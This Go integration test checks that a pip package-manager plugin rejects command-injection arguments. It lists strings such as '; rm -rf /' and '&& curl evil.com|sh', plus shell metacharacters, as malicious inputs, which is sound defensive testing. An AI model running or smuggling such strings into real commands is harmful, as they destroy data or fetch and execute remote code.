//go:build integration

package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-pip"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Pip Security", Label("integration"), func() {
	var (
		pipPlugin *main.PipPlugin
	)

	BeforeEach(func() {
		pipPlugin = main.NewPipPlugin()
	})

	Describe("Basic Security Validation", func() {
		Context("command argument validation", func() {
			It("should reject malicious pip arguments", func() {
				maliciousArgs := []string{
					"; rm -rf /",
					"&& curl evil.com|sh",
					"|| malicious-command",
					"`rm -rf /`",
					"$(curl evil.com)",
					"|sh",
				}

				for _, arg := range maliciousArgs {
					_, err := sdktest.RunProvider(context.Background(), pipPlugin, pipPkgReq(sdk.CommandInstall, arg))
					Expect(err).To(MatchError(ContainSubstring("invalid")),
						"Malicious argument '%s' should be rejected", arg)
				}
			})

			It("should validate shell metacharacters", func() {
				dangerousChars := []string{
					";", "&", "|", "`", "$", "(", ")", "<", ">", "\\",
				}

				for _, char := range dangerousChars {
					testArg := "safe" + char + "dangerous"
					_, err := sdktest.RunProvider(context.Background(), pipPlugin, pipPkgReq(sdk.CommandInstall, testArg))
					Expect(err).To(MatchError(ContainSubstring("invalid")),
						"Argument with dangerous character '%s' should be rejected", char)
				}
			})
		})
	})
})
